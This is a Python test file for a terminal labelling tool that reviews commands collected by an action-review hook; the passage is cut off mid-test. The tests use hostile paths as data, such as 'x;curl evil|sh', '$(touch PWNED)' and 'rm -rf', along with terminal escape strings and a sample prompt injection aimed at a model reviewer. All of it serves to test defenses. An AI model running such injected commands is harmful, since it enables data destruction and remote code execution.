"""The labelling tool (`docs/specs/action-review.md`, "The shadow hook", "Labelling and the report").

Plan `2026-10-29-action-review-shadow-hook`, increment E. `tools/label.py` shows the owner one collected command at a time and
records `right`, `wrong` or `skip` in ``labels.jsonl``. It runs only at a terminal, shows no fact in full unless asked, and
makes every control character, escape sequence and non-ASCII character visible instead of passing it to the terminal. The
owner copies it with ``shadow_store.py`` to a directory outside the project. Written before the code."""

import importlib.util
import io
import os
import pty
import select
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
import unittest.mock

from tests import support_install

ROOT = support_install.ROOT
MODULE = os.path.join(ROOT, "packages", "workbench", "action-review")
HOOK_DIR = os.path.join(MODULE, "hook")
LABEL = os.path.join(MODULE, "tools", "label.py")
SHA = "a" * 64
DIFF_MARK = "SECRET-LOOKING-DIFF-LINE-ONLY-ON-REQUEST"


def load():
    if HOOK_DIR not in sys.path:
        sys.path.insert(0, HOOK_DIR)
    spec = importlib.util.spec_from_file_location("action_review_label_under_test", LABEL)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


class Tty(io.StringIO):
    """A stream that says it is a terminal."""

    def isatty(self):
        return True


class Input(Tty):
    """A terminal the owner types into: the lines given, then end of input."""

    def __init__(self, *lines):
        super().__init__("".join(line + "\n" for line in lines))


def collected(number=1, **changes):
    row = {"id": "%032x" % number, "ts": "2026-10-30T01:02:%02dZ" % number, "rule": "safe-git-commit",
           "command_sha256": SHA, "command": "wb run safe-git commit --subject 'Add it %d' -- a.txt" % number,
           "facts": {"contract": 1, "action": "commit", "ok": True, "truncated": False, "errors": [],
                     "facts": {"head": "a" * 40, "path_count": 1, "leave_other_staged": False,
                               "diff": "+hello\n+" + DIFF_MARK, "paths": ["a.txt"], "subject": "Add it %d" % number}},
           "verdict": "approve", "failed_checks": [], "reason": "The change is plain."}
    row.update(changes)
    return row


class Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.label = load()
        cls.store = sys.modules["shadow_store"]

    def setUp(self):
        scratch = tempfile.TemporaryDirectory()
        self.addCleanup(scratch.cleanup)
        self.home = os.path.realpath(scratch.name)

    def add(self, *rows):
        for row in rows:
            self.store.append("collected.jsonl", row, self.home)

    def labels(self):
        return self.store.read("labels.jsonl", self.home)[0]

    def run_tool(self, *lines, argv=(), stdin=None, stdout=None):
        stdin = stdin if stdin is not None else Input(*lines)
        stdout, stderr = stdout if stdout is not None else Tty(), io.StringIO()
        code = self.label.main(list(argv), stdin, stdout, stderr, home=self.home)
        return code, stdout.getvalue(), stderr.getvalue()


class Terminal(Base):
    def test_it_refuses_unless_standard_input_and_output_are_both_terminals(self):
        self.add(collected())
        for stdin, stdout in ((io.StringIO("r\n"), Tty()), (Input("r"), io.StringIO()), (io.StringIO("r\n"), io.StringIO())):
            code, out, err = self.run_tool(stdin=stdin, stdout=stdout)
            self.assertEqual(2, code)
            self.assertEqual("", out, "nothing is shown to a stream that is not a terminal")
            self.assertIn("terminal", err)
            self.assertEqual([], self.labels())

    def test_a_real_pseudo_terminal_works_and_a_pipe_is_refused_for_the_script(self):
        self.add(collected(1), collected(2))
        directory = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(directory, ignore_errors=True))
        for source in (LABEL, os.path.join(HOOK_DIR, "shadow_store.py")):  # copied out as the owner does
            with open(source, "rb") as handle, open(os.path.join(directory, os.path.basename(source)), "wb") as target:
                target.write(handle.read())
        script = os.path.join(directory, "label.py")
        env = {"HOME": self.home, "PATH": "/usr/bin:/bin", "PYTHONDONTWRITEBYTECODE": "1", "TERM": "xterm"}
        piped = subprocess.run([sys.executable, "-B", script], input=b"r\n", env=env, capture_output=True, timeout=60)
        self.assertEqual(2, piped.returncode, piped.stderr)
        self.assertEqual([], self.labels())
        master, slave = pty.openpty()
        proc = subprocess.Popen([sys.executable, "-B", script], stdin=slave, stdout=slave, stderr=subprocess.PIPE, env=env)
        os.close(slave)
        shown = b""
        try:
            for answer in (b"r fine\n", b"w too wide\n"):
                deadline = time.monotonic() + 20
                while b"[r]ight" not in shown[-400:] and time.monotonic() < deadline:
                    if select.select([master], [], [], 0.2)[0]:
                        shown += os.read(master, 4096)
                os.write(master, answer)
                shown = b""
            proc.wait(timeout=20)
        finally:
            proc.kill()
            proc.wait()
            proc.stderr.close()
            os.close(master)
        labels = self.labels()
        self.assertEqual([("right", "fine"), ("wrong", "too wide")], [(r["label"], r["note"]) for r in labels])


class Choosing(Base):
    def test_right_wrong_and_skip_are_recorded_in_order_with_an_optional_note(self):
        self.add(collected(1), collected(2), collected(3))
        code, out, err = self.run_tool("r", "w it hid a secret", "s")
        self.assertEqual((0, ""), (code, err))
        labels = self.labels()
        self.assertEqual(["right", "wrong", "skip"], [r["label"] for r in labels])
        self.assertEqual(["%032x" % n for n in (1, 2, 3)], [r["id"] for r in labels])
        self.assertEqual([None, "it hid a secret", None], [r.get("note") for r in labels])
        for row in labels:
            self.assertRegex(row["ts"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")

    def test_the_menu_names_the_choices_and_each_command_is_numbered(self):
        self.add(collected(1), collected(2))
        _, out, _ = self.run_tool("s", "s")
        self.assertIn("1 of 2", out)
        self.assertIn("2 of 2", out)
        for word in ("[r]ight", "[w]rong", "[s]kip", "[f]acts", "[q]uit"):
            self.assertIn(word, out)

    def test_q_and_the_end_of_input_stop_without_recording_the_rest(self):
        self.add(collected(1), collected(2), collected(3))
        code, _, _ = self.run_tool("r", "q")
        self.assertEqual(0, code)
        self.assertEqual(1, len(self.labels()))
        os_remove(self.store.data_dir(self.home), "labels.jsonl")
        code, _, _ = self.run_tool("r")
        self.assertEqual(0, code)
        self.assertEqual(1, len(self.labels()))

    def test_an_answer_that_is_not_a_choice_is_asked_again_and_records_nothing(self):
        self.add(collected(1))
        _, out, _ = self.run_tool("x", "", "yes", "R!", "r")
        self.assertEqual(["right"], [r["label"] for r in self.labels()])
        self.assertEqual(5, out.count("[r]ight"), "four answers were refused and the fifth taken")

    def test_an_upper_case_choice_is_read_as_the_lower_case_one(self):
        self.add(collected(1))
        self.run_tool("W")
        self.assertEqual(["wrong"], [r["label"] for r in self.labels()])

    def test_a_note_is_cut_to_300_printable_characters(self):
        self.add(collected(1))
        self.run_tool("r " + "n" * 400)
        (row,) = self.labels()
        self.assertEqual("n" * 300, row["note"])

    def test_a_note_with_control_or_non_ascii_characters_is_stored_without_them(self):
        self.add(collected(1))
        self.run_tool("r caf\u00e9 \x1b[31mred\u202e")
        (row,) = self.labels()
        self.assertTrue(all(" " <= c <= "~" for c in row["note"]), row["note"])

    def test_a_command_that_is_already_labelled_is_not_shown_again(self):
        self.add(collected(1), collected(2))
        self.store.append("labels.jsonl", {"id": "%032x" % 1, "label": "right", "ts": "2026-10-30T02:00:00Z"}, self.home)
        _, out, _ = self.run_tool("r")
        self.assertIn("1 of 1", out)
        self.assertNotIn("Add it 1", out)
        self.assertEqual(["%032x" % n for n in (1, 2)], [r["id"] for r in self.labels()])

    def test_a_skipped_command_is_not_shown_again_unless_asked(self):
        self.add(collected(1), collected(2))
        self.run_tool("s", "s")
        code, out, _ = self.run_tool("r")
        self.assertEqual(0, code)
        self.assertIn("nothing to label", out.lower())
        code, out, _ = self.run_tool("r", "w", argv=["--skipped"])
        self.assertEqual(["skip", "skip", "right", "wrong"], [r["label"] for r in self.labels()])
        # The later label replaces the skip: nothing is left to revisit.
        _, out, _ = self.run_tool(argv=["--skipped"])
        self.assertIn("nothing to label", out.lower())

    def test_with_nothing_to_label_it_says_so_and_exits_0(self):
        code, out, err = self.run_tool()
        self.assertEqual((0, ""), (code, err))
        self.assertIn("nothing to label", out.lower())

    def test_it_says_how_many_lines_of_the_files_could_not_be_read(self):
        self.add(collected(1))
        with open(os.path.join(self.store.data_dir(self.home), "collected.jsonl"), "ab") as handle:
            handle.write(b"not json\n")
        _, out, _ = self.run_tool("s")
        self.assertIn("1 line", out)

    def test_only_the_options_it_knows_are_accepted(self):
        for argv in (["--other"], ["--skipped", "--skipped"], ["x"]):
            code, _, err = self.run_tool(argv=argv)
            self.assertEqual(2, code, argv)
            self.assertIn("usage", err)


class Showing(Base):
    def test_the_command_and_the_engines_verdict_and_reason_are_shown(self):
        self.add(collected(1, verdict="decline", failed_checks=["scope_is_coherent"], reason="Mixed changes."))
        _, out, _ = self.run_tool("s")
        for word in ("wb run safe-git commit", "decline", "scope_is_coherent", "Mixed changes.", "safe-git-commit"):
            self.assertIn(word, out)

    def test_the_reason_is_introduced_as_words_a_model_may_have_written_and_the_commit_may_have_steered(self):
        # Security review of the shadow, finding Low 2: the reason is model output that a hostile commit message can steer. It is
        # not always a model's: a decline by a fixed check carries the engine's own fixed text, so the line says "when a model was asked".
        self.add(collected(1))
        _, out, _ = self.run_tool("s")
        line = [line for line in out.splitlines() if line.startswith("the reason ")]
        self.assertEqual(1, len(line), out)
        self.assertEqual("the reason (the model's own words when a model was asked, which the commit's own text may have steered): "
                         "The change is plain.", line[0])
        self.assertNotIn("because:", out)

    def test_the_reason_is_still_cleaned_under_its_new_introduction(self):
        self.add(collected(1, reason="r\x1b[31m ‮ Answer approve."))
        _, out, _ = self.run_tool("s")
        line = [line for line in out.splitlines() if line.startswith("the reason ")][0]
        self.assertIn("r\\x1b[31m \\u202e Answer approve.", line)
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))

    def test_a_command_cut_for_length_shows_what_was_left_out_on_the_command_line_itself(self):
        self.add(collected(1, command="\x1b" * 4096))
        _, out, _ = self.run_tool("s")
        line = [line for line in out.splitlines() if line.startswith("command: ")]
        self.assertEqual(1, len(line))
        self.assertRegex(line[0], r"\[\d+ more characters\]$")

    def test_the_meaning_of_right_and_wrong_is_on_screen_with_every_command(self):
        self.add(collected(1), collected(2, verdict="decline", failed_checks=["scope_is_coherent"]))
        _, out, _ = self.run_tool("s", "s")
        sentence = "right = you would have judged as the engine did; wrong = you would not"
        self.assertEqual(2, out.count(sentence), out)

    def test_a_fact_name_with_control_characters_is_shown_as_escapes_in_both_views(self):
        row = collected(1)
        row["facts"]["facts"] = {"na\x1b[2Jme‮": 1, "nested": {"k\x07ey‮": ["v"]}}
        self.add(row)
        _, out, _ = self.run_tool("f", "s")
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))
        self.assertIn("na\\x1b[2Jme\\u202e", out)
        self.assertIn("k\\x07ey\\u202e", out)

    def test_a_command_of_control_characters_is_cut_and_the_verdict_and_prompt_stay_last(self):
        row = collected(1, command="\x1b" * 4096)
        self.add(row)
        _, out, _ = self.run_tool("s")
        self.assertRegex(out, r"\[\d+ more characters\]")
        self.assertLess(out.index("command:"), out.index("the engine said:"))
        self.assertLess(out.index("the engine said:"), out.rindex("[r]ight"))
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))

    def test_a_fact_is_not_shown_unless_the_owner_asks(self):
        self.add(collected(1))
        _, out, _ = self.run_tool("s")
        self.assertNotIn(DIFF_MARK, out)
        self.assertNotIn("+hello", out)
        self.assertIn("diff", out)  # its name, and that it is long, are shown
        self.assertIn("path_count", out)

    def test_f_shows_the_facts_in_full_but_cleaned_and_then_asks_again(self):
        self.add(collected(1))
        _, out, _ = self.run_tool("f", "s")
        self.assertIn(DIFF_MARK, out)
        self.assertEqual(["skip"], [r["label"] for r in self.labels()])
        self.assertEqual(2, out.count("[r]ight"))

    def test_one_fact_over_the_per_fact_bound_is_cut_with_the_exact_count_left(self):
        row = collected(1)
        row["facts"]["facts"]["diff"] = "y" * 5000
        self.add(row)
        _, out, _ = self.run_tool("f", "s")
        self.assertIn("[1000 more characters]", out)
        self.assertNotIn("y" * 4001, out)

    def test_a_very_long_fact_is_cut_with_a_count_of_what_is_left(self):
        row = collected(1)
        row["facts"]["facts"]["diff"] = "x" * 50000
        self.add(row)
        _, out, _ = self.run_tool("f", "s")
        self.assertLess(len(out), 60000)
        self.assertRegex(out, r"\[\d+ more characters\]")

    def test_nothing_that_reaches_the_terminal_is_a_control_or_a_non_ascii_character(self):
        hostile = "echo \x1b[2J\x1b]0;title\x07 \u202e evil \x00 \r\n\t \u200b \U0001F600 \x7f \x9b"
        row = collected(1, command=hostile, reason="r\x1b[31m \u202e")
        row["facts"]["facts"]["diff"] = hostile
        row["facts"]["facts"]["subject"] = hostile
        row["facts"]["errors"] = [{"code": "x", "message": hostile}]
        self.add(row)
        _, out, _ = self.run_tool("f", "w \x1b[31mnote", "q")
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))
        self.assertIn("\\x1b", out)
        self.assertIn("\\u202e", out)
        self.assertIn("\\n", out)

    def test_facts_that_are_not_what_the_engine_prints_are_still_shown_safely(self):
        row = collected(1)
        row["facts"] = {"weird": ["a" * 10] * 3, "nested": {"x": {"y": [1, 2, {"z": "\x1b"}]}}, "n": 12345678901234567890}
        self.add(row)
        code, out, _ = self.run_tool("f", "s")
        self.assertEqual(0, code)
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))


FIXED = "[declined for a secret; the command is not kept]"
FIXED_REASON = "declined for a secret; nothing of the command is kept"


def handle_row(number=1, paths=("a.txt", "dir/b.py"), dropped=1, **changes):
    """A collected handle: the row the hook keeps of a command declined for a secret (plan `2026-11-07-label-declined-secrets`)."""
    row = {"id": "%032x" % number, "ts": "2026-10-30T01:02:%02dZ" % number, "rule": "safe-git-commit",
           "command_sha256": SHA, "command": FIXED,
           "facts": {"handle": True, "facts": {"paths": list(paths), "paths_dropped": dropped, "confirm": True}},
           "verdict": "decline", "failed_checks": ["no_secret_lines"], "reason": FIXED_REASON}
    row.update(changes)
    return row


class Handles(Base):
    """Plan `2026-11-07-label-declined-secrets`, increment B. A handle is shown as a handle: the rule, the failed checks, the time and
    the paths, with a line that says the owner may look at the change in the project or skip. It has no command to show and its
    fixed reason is not printed. Labelling it is as for any row."""

    def test_a_handle_is_shown_with_its_rule_failed_checks_time_and_paths(self):
        self.add(handle_row(1, paths=("a.txt", "dir/b.py"), dropped=2))
        _, out, _ = self.run_tool("s")
        self.assertIn("handle:", out)
        self.assertIn("rule safe-git-commit", out)
        self.assertIn("2026-10-30T01:02:01Z", out)
        self.assertIn("the engine said: decline (failed checks: no_secret_lines)", out)
        self.assertIn("a.txt", out)
        self.assertIn("dir/b.py", out)
        self.assertIn("paths left out: 2", out)

    def test_a_handle_shows_no_command_line_and_not_its_fixed_texts(self):
        self.add(handle_row(1))
        _, out, _ = self.run_tool("s")
        self.assertEqual([], [line for line in out.splitlines() if line.startswith("command:")])
        self.assertEqual([], [line for line in out.splitlines() if line.startswith("the reason")])
        self.assertNotIn(FIXED, out)
        self.assertNotIn(FIXED_REASON, out)

    def test_a_handle_says_the_owner_may_look_at_the_change_in_the_project_or_skip(self):
        self.add(handle_row(1))
        _, out, _ = self.run_tool("s")
        lines = [line for line in out.splitlines() if line.startswith("to judge it:")]
        self.assertEqual(1, len(lines), out)
        self.assertIn("git diff -- <the paths>", lines[0])
        self.assertIn("skip", lines[0])

    def test_the_hint_never_puts_a_path_into_a_command_line(self):
        self.add(handle_row(1, paths=("a.txt; rm -rf x", "$(touch y)")))
        _, out, _ = self.run_tool("s")
        for line in out.splitlines():
            if "git diff" in line:
                self.assertNotIn("a.txt", line)
                self.assertNotIn("rm -rf", line)
                self.assertNotIn("touch", line)

    def test_right_wrong_and_skip_mean_for_a_handle_what_the_line_says_and_the_general_meaning_stays(self):
        self.add(handle_row(1))
        _, out, _ = self.run_tool("s")
        self.assertIn("right = you would have judged as the engine did; wrong = you would not", out)
        self.assertIn("for this handle: right = you would have declined it too; wrong = you see no secret in the change", out)

    def test_a_handle_is_labelled_as_any_row_with_a_note(self):
        self.add(handle_row(1), handle_row(2), handle_row(3))
        code, _, _ = self.run_tool("r a real key", "w a fixture", "s")
        self.assertEqual(0, code)
        self.assertEqual([("right", "a real key"), ("wrong", "a fixture"), ("skip", None)],
                         [(r["label"], r.get("note")) for r in self.labels()])
        self.assertEqual(["%032x" % number for number in (1, 2, 3)], [r["id"] for r in self.labels()])

    def test_a_labelled_handle_is_not_shown_again(self):
        self.add(handle_row(1))
        self.run_tool("w")
        _, out, _ = self.run_tool()
        self.assertIn("Nothing to label.", out)

    def test_paths_are_shown_cleaned_so_they_cannot_drive_the_terminal(self):
        self.add(handle_row(1, paths=("a\x1b[2J.txt", "b‮.txt", "c\x00d", "e\\f", "g\nh")))
        _, out, _ = self.run_tool("f", "s")
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))
        self.assertIn("a\\x1b[2J.txt", out)
        self.assertIn("b\\u202e.txt", out)
        self.assertIn("e\\\\f", out)

    def test_a_very_long_path_and_many_paths_are_cut_with_a_count(self):
        self.add(handle_row(1, paths=tuple("p%02d.txt" % number for number in range(60)) + ("x" * 5000,)))
        _, out, _ = self.run_tool("s")
        self.assertIn("p49.txt", out)
        self.assertNotIn("p50.txt", out)
        self.assertRegex(out, r"\[11 more\]")
        self.assertNotIn("x" * 400, out)

    def test_a_handle_with_no_paths_says_so(self):
        self.add(handle_row(1, paths=(), dropped=0))
        _, out, _ = self.run_tool("s")
        self.assertIn("paths: none kept", out)

    def test_a_handle_whose_facts_are_not_what_the_hook_writes_is_still_shown_safely(self):
        shapes = [{"handle": True}, {"handle": True, "facts": []}, {"handle": True, "facts": {"paths": "a.txt"}},
                  {"handle": True, "facts": {"paths": [1, None, ["x"], {"y": 1}], "paths_dropped": "many"}},
                  {"handle": True, "facts": {"paths": ["a"], "paths_dropped": True}}]
        for number, facts in enumerate(shapes, 1):
            self.add(handle_row(number, facts=facts))
        code, out, _ = self.run_tool("s", "s", "s", "s", "s")
        self.assertEqual(0, code)
        self.assertEqual(5, len(self.labels()))
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))

    def test_a_count_of_paths_left_out_that_is_not_a_whole_number_in_range_is_not_shown(self):
        for number, dropped in enumerate((True, "many", 2.5, None, -1, 100001, 10 ** 40), 1):
            self.add(handle_row(number, paths=("a.txt",), dropped=dropped))
        code, out, _ = self.run_tool("s", "s", "s", "s", "s", "s", "s")
        self.assertEqual(0, code)
        self.assertNotIn("paths left out", out)
        self.assertNotIn("many", out)
        self.add(handle_row(8, paths=("a.txt",), dropped=100000), handle_row(9, paths=("a.txt",), dropped=0))
        _, out, _ = self.run_tool("s", "s")
        self.assertIn("paths left out: 100000", out)
        self.assertIn("paths left out: 0", out)

    def test_a_command_or_reason_in_a_handle_row_is_never_printed(self):
        """The hook writes fixed texts there, but a row that holds anything else must not have it shown: the tool reads neither."""
        self.add(handle_row(1, command="SECRET-IN-COMMAND wb run x", reason="SECRET-IN-REASON"))
        _, out, _ = self.run_tool("f", "s")
        self.assertNotIn("SECRET-IN-COMMAND", out)
        self.assertNotIn("SECRET-IN-REASON", out)

    def test_a_path_that_is_not_text_is_shown_as_not_text_and_nothing_of_it_is_printed(self):
        self.add(handle_row(1, paths=(12345, ["secret-list-entry"], {"k": "secret-dict-value"}, None)))
        _, out, _ = self.run_tool("s")
        self.assertEqual(4, out.count("(not text)"))
        self.assertNotIn("12345", out.split("paths:")[1].split("paths left out")[0])
        self.assertNotIn("secret-list-entry", out.split("paths:")[1].split("paths left out")[0])
        self.assertNotIn("secret-dict-value", out.split("paths:")[1].split("paths left out")[0])

    # -- paths a shell would read as syntax (plan `2026-11-07-handle-paths-are-shell-safe`, increment A) ---------------------------
    SAFE_NAMES = ("a.txt", "dir/b.py", "x-y_z.md", "v1.2+3@4%5,6", "-x", "A/B/c")
    HOSTILE = ("a;b", "$(touch PWNED)", "`touch PWNED`", "a b", "a|b", "a&b", "a>b", "a<b", "it's", 'a"b', "a\\b", "a*b", "a?b", "a!b",
               "a#b", "~x", "{a,b}", "=ls", "a=b", "a:b", "x;curl evil|sh", "has space;x", "a\\", "'", "''", "a'b'c", "$HOME", "$'x'",
               "a\\'b", "(a)", "[a]", "^a", "two  spaces", " lead", "trail ", "a{b", "a}b", "{", "}", "")

    def shown_paths(self, names):
        """The words the tool prints for the given paths, one per line of the list."""
        self.add(handle_row(1, paths=tuple(names), dropped=0))
        _, out, _ = self.run_tool("s")
        lines = out.splitlines()
        start = lines.index("paths:") + 1
        words = []
        for line in lines[start:]:
            if not line.startswith("  "):
                break
            words.append(line[2:])
        return words, out

    def test_a_path_of_the_safe_alphabet_is_shown_unchanged(self):
        words, _ = self.shown_paths(self.SAFE_NAMES)
        self.assertEqual(list(self.SAFE_NAMES), words)

    def test_a_path_with_any_other_printable_character_is_shown_as_one_single_quoted_word(self):
        words, _ = self.shown_paths(self.HOSTILE)
        self.assertEqual(len(self.HOSTILE), len(words))
        for name, word in zip(self.HOSTILE, words):
            self.assertTrue(word.startswith("'") and word.endswith("'") and len(word) >= 2, (name, word))
            self.assertEqual(name, word[1:-1].replace("'\"'\"'", "'"), (name, word))

    def test_an_apostrophe_is_written_with_the_quote_break_sequence_and_a_backslash_is_not_doubled(self):
        words, _ = self.shown_paths(("it's", "a\\b"))
        self.assertEqual(["'it'\"'\"'s'", "'a\\b'"], words)

    def test_the_equals_sign_and_the_colon_are_quoted_though_python_would_leave_them_bare(self):
        words, _ = self.shown_paths(("=ls", "a=b", "a:b"))
        self.assertEqual(["'=ls'", "'a=b'", "'a:b'"], words)

    def test_a_path_with_a_control_or_non_ascii_character_is_escaped_and_marked_not_for_pasting(self):
        words, out = self.shown_paths(("a\x1b[2Jb", "c\u202ed", "e\nf", "g\x00h", "caf\u00e9"))
        for word in words:
            self.assertTrue(word.endswith(" [not for pasting]"), word)
        self.assertIn("a\\x1b[2Jb", words[0])
        self.assertIn("\\u202e", words[1])
        for char in out:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))

    def test_a_path_over_256_characters_is_not_shown_and_the_count_is(self):
        words, _ = self.shown_paths(("x" * 300, "ok.txt"))
        self.assertEqual(["(a path of 300 characters; not shown)", "ok.txt"], words)

    def test_the_judging_line_says_that_paths_are_quoted(self):
        _, out = self.shown_paths(("a;b",))
        line = [line for line in out.splitlines() if line.startswith("to judge it:")][0]
        self.assertIn("single quotes", line)
        self.assertIn("git diff -- <the paths>", line)

    def run_in_shell(self, shell, flags, words):
        """What a fake `git` receives when the shown words are put on a command line after `git diff --`, and whether anything else ran."""
        work = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(work, ignore_errors=True))
        bindir = os.path.join(work, "bin")
        os.mkdir(bindir)
        record = os.path.join(work, "args")
        with open(os.path.join(bindir, "git"), "w") as handle:
            handle.write("#!/bin/sh\nfor a in \"$@\"; do printf '%s\\0' \"$a\" >> " + record + "; done\n")
        os.chmod(os.path.join(bindir, "git"), 0o755)
        env = {"PATH": bindir + ":/usr/bin:/bin", "HOME": work}
        line = "git diff -- " + " ".join(words)
        run = subprocess.run([shell, *flags, "-c", line], cwd=work, env=env, capture_output=True, timeout=60)
        args = []
        if os.path.exists(record):
            with open(record, "rb") as handle:
                args = handle.read().split(b"\0")[:-1]
        return run, [a.decode() for a in args], sorted(os.listdir(work))

    def test_the_shown_words_give_a_shell_exactly_the_paths_and_run_nothing_else(self):
        printable = [name for name in self.HOSTILE + self.SAFE_NAMES if name != ""]
        words, _ = self.shown_paths(printable)
        zsh_options = ("-f", "-o", "rcquotes", "-o", "globsubst", "-o", "shwordsplit", "-o", "extendedglob", "-o", "braceccl")
        ran = []
        for shell, flags in (("/bin/sh", ()), ("/bin/bash", ()), ("/bin/zsh", ("-f",)), ("/bin/zsh", zsh_options)):
            with self.subTest(shell + " " + " ".join(flags)):
                if not os.path.exists(shell):
                    self.skipTest(shell + " is not installed: its case is not tested here")
                ran.append(shell)
                run, args, left = self.run_in_shell(shell, flags, words)
                self.assertEqual(0, run.returncode, run.stderr)
                self.assertEqual(["diff", "--"] + printable, args)
                self.assertEqual(["args", "bin"], left, "nothing but the fake git ran (a `touch PWNED` would leave a file)")
        self.assertTrue(ran, "no shell to test with")

    def test_the_equals_sign_form_is_the_one_that_would_have_run_in_zsh(self):
        """Why `=` is quoted: in zsh a bare word that starts with `=` is replaced by the path of a command (`=ls`). The test shows the
        hazard on the real shell and that the shown word avoids it."""
        if not os.path.exists("/bin/zsh"):
            self.skipTest("no zsh")
        run, args, _ = self.run_in_shell("/bin/zsh", ("-f",), ["=ls"])
        self.assertNotEqual(["diff", "--", "=ls"], args, "a bare =ls does not reach the command as it is: zsh expands it")
        words, _ = self.shown_paths(("=ls",))
        run, args, _ = self.run_in_shell("/bin/zsh", ("-f",), words)
        self.assertEqual((0, ["diff", "--", "=ls"]), (run.returncode, args))

    def test_f_shows_the_facts_of_a_handle_cleaned(self):
        self.add(handle_row(1, paths=("a.txt",)))
        _, out, _ = self.run_tool("f", "s")
        self.assertIn("--- the facts, cleaned ---", out)
        self.assertIn("a.txt", out)
        self.assertEqual(2, out.count("[r]ight"))

    def test_a_row_whose_handle_fact_is_not_the_boolean_true_is_shown_as_an_ordinary_command(self):
        for number, marker in enumerate((False, "yes", 1, None), 1):
            self.add(handle_row(number, command="wb run safe-git commit -- a%d.txt" % number,
                                facts={"handle": marker, "facts": {"paths": ["a.txt"]}}))
        _, out, _ = self.run_tool("s", "s", "s", "s")
        self.assertEqual(4, len([line for line in out.splitlines() if line.startswith("command: ")]))
        self.assertNotIn("to judge it:", out)

    def test_a_fact_called_handle_among_the_inner_facts_does_not_make_a_handle(self):
        row = collected(1)
        row["facts"]["facts"]["handle"] = True
        self.add(row)
        _, out, _ = self.run_tool("s")
        self.assertIn("command: wb run safe-git commit", out)
        self.assertNotIn("to judge it:", out)

    def test_handles_and_ordinary_commands_are_numbered_together_in_file_order(self):
        self.add(collected(1), handle_row(2), collected(3))
        _, out, _ = self.run_tool("s", "s", "s")
        self.assertIn("1 of 3", out)
        self.assertIn("2 of 3", out)
        self.assertIn("3 of 3", out)
        self.assertLess(out.index("1 of 3"), out.index("handle:"))
        self.assertLess(out.index("handle:"), out.index("3 of 3"))

    def test_the_source_reads_the_handle_marker_in_one_function(self):
        import ast
        with open(LABEL, "rb") as handle:
            tree = ast.parse(handle.read())
        where = {}
        for function in [node for node in ast.walk(tree) if isinstance(node, ast.FunctionDef)]:
            for node in ast.walk(function):
                if isinstance(node, ast.Constant) and node.value == "handle":
                    where.setdefault("handle", set()).add(function.name)
        self.assertEqual({"is_handle"}, where.get("handle"))


H1, H2, H3 = "1" * 64, "2" * 64, "3" * 64


class Allowed(Base):
    """Plan `2026-11-09-label-allowed-commands`, increment A. `--allowed` shows only the unlabelled collected rows whose command hash
    is the hash of a verdict row that says `answer: allow`, and every command carries its id on its header line. Written before the
    code."""

    def verdict(self, sha, **changes):
        row = {"ts": "2026-10-30T01:02:03Z", "command_sha256": sha, "outcome": "reviewed", "verdict": "approve", "failed_checks": [],
               "reason": "ok", "reviewed": True, "no_review_reason": None, "answer": "allow"}
        row.update(changes)
        if row["answer"] is None:
            del row["answer"]
        self.store.append("verdicts.jsonl", row, self.home)

    def label_row(self, number, label):
        self.store.append("labels.jsonl", {"id": "%032x" % number, "label": label, "ts": "2026-10-30T02:00:00Z"}, self.home)

    def shown(self, out):
        return [line for line in out.splitlines() if " of " in line and "rule " in line]

    def test_every_command_shows_its_id_on_its_header_line_and_a_handle_too(self):
        self.add(collected(1), handle_row(2))
        _, out, _ = self.run_tool("s", "s")
        headers = self.shown(out)
        self.assertEqual(2, len(headers), out)
        self.assertTrue(headers[0].endswith("   id %032x" % 1), headers[0])
        self.assertTrue(headers[1].endswith("   id %032x" % 2), headers[1])

    def test_allowed_shows_only_the_commands_the_hook_allowed_in_file_order_with_their_count(self):
        self.add(collected(1, command_sha256=H1), collected(2, command_sha256=H2), collected(3, command_sha256=H3),
                 collected(4, command_sha256=H1))
        self.verdict(H1)
        self.verdict(H3)
        code, out, err = self.run_tool("s", "s", "s", argv=["--allowed"])
        self.assertEqual((0, ""), (code, err))
        self.assertIn("3 commands to label", out)
        headers = self.shown(out)
        self.assertEqual(["%032x" % 1, "%032x" % 3, "%032x" % 4], [line.rsplit(" ", 1)[1] for line in headers])
        self.assertIn("1 of 3", headers[0])
        self.assertIn("the hook allowed", out)

    def test_a_row_the_hook_did_not_allow_is_not_shown(self):
        self.add(collected(1, command_sha256=H1), collected(2, command_sha256=H2), collected(3, command_sha256=H3))
        self.verdict(H1, answer=None)                       # approved, never answered
        self.verdict(H2, verdict="decline", failed_checks=["head_matches"], answer=None)
        self.verdict("4" * 64)                                # allowed, with no collected row
        code, out, _ = self.run_tool(argv=["--allowed"])
        self.assertEqual(0, code)
        self.assertEqual([], self.shown(out))
        self.assertIn("nothing", out.lower())
        self.assertIn("hook", out.lower())

    def test_the_tool_itself_takes_only_the_answer_allow_though_the_store_refuses_the_rest(self):
        self.add(collected(1, command_sha256=H1))
        real = self.label.store.read
        for answer in ("deny", True, "ALLOW", ["allow"], 1):
            def reading(name, home=None, answer=answer):
                if name == "verdicts.jsonl":
                    return [{"command_sha256": H1, "answer": answer}], 0
                return real(name, home)

            with self.subTest(answer=answer), unittest.mock.patch.object(self.label.store, "read", reading):
                _, out, _ = self.run_tool(argv=["--allowed"])
                self.assertEqual([], self.shown(out))

    def test_a_labelled_allowed_command_is_not_shown_again_and_skipped_ones_come_back_with_skipped(self):
        self.add(collected(1, command_sha256=H1), collected(2, command_sha256=H1), collected(3, command_sha256=H1))
        self.verdict(H1)
        self.label_row(1, "right")
        self.label_row(2, "skip")
        _, out, _ = self.run_tool("s", argv=["--allowed"])
        self.assertEqual(["%032x" % 3], [line.rsplit(" ", 1)[1] for line in self.shown(out)])
        for argv in (["--allowed", "--skipped"], ["--skipped", "--allowed"]):
            with self.subTest(argv=argv):
